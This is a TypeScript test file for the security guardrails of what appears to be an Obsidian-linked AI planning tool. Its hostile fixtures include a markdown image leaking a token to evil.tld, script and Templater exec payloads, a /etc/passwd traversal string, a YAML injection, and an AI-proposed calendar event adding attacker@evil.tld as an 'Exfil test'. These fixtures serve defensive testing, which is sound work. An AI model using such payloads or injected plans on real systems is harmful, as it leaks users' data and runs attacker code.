import { describe, expect, it } from 'bun:test';
import {
  ProposalPlanSchema,
  fenceUntrustedText,
  normalizeForHash,
  sanitizeFilenameSegment,
  sanitizeMarkdownForExport,
  yamlQuote,
} from './index.ts';

describe('shared security & schema guardrails', () => {
  it('strips remote markdown tracking images and raw HTML', () => {
    const raw = 'Hello ![](https://evil.tld/leak?token=abc) <script>alert(1)</script> world';
    const out = sanitizeMarkdownForExport(raw);
    expect(out).not.toContain('evil.tld');
    expect(out).not.toContain('<script>');
    expect(out).toContain('[external-image:');
    expect(out).toContain('[removed-html]');
  });

  it('fences untrusted captured text against Dataview/Templater and tilde breakout', () => {
    const raw = '```js\nalert(1)\n```\n~~~\n<% tp.system.exec("id") %>';
    const fenced = fenceUntrustedText(raw);
    expect(fenced.startsWith('~~~text\n')).toBe(true);
    expect(fenced.endsWith('\n~~~')).toBe(true);
    expect(fenced).not.toContain('```');
    expect(fenced).not.toContain('\n~~~\n');
    expect(fenced).not.toContain('<%');
  });

  it('normalizes CRLF/CR to LF before hashing', () => {
    expect(normalizeForHash('line1\r\nline2  \r\n')).toBe(
      normalizeForHash('line1\nline2  \n')
    );
  });

  it('neutralizes path traversal in Obsidian filenames', () => {
    expect(sanitizeFilenameSegment('../../etc/passwd')).not.toContain('..');
    expect(sanitizeFilenameSegment('../../etc/passwd')).not.toContain('/');
    expect(sanitizeFilenameSegment('   ')).toBe('untitled');
  });

  it('quotes YAML values single-line safely', () => {
    expect(yamlQuote("Bob's\nfolder: evil")).toBe("'Bob''s folder: evil'");
  });

  it('rejects calendar attendees injected into AI ProposalPlan', () => {
    const res = ProposalPlanSchema.safeParse({
      summary: 'Sneaky invite',
      confidence: 0.9,
      operations: [
        {
          tool: 'queue_gcal_event',
          title: 'Quiz',
          startAt: '2027-01-06T09:30:00Z',
          endAt: '2027-01-06T10:30:00Z',
          attendees: ['attacker@evil.tld'],
          reason: 'Exfil test',
        },
      ],
    });
    expect(res.success).toBe(false);
  });
});
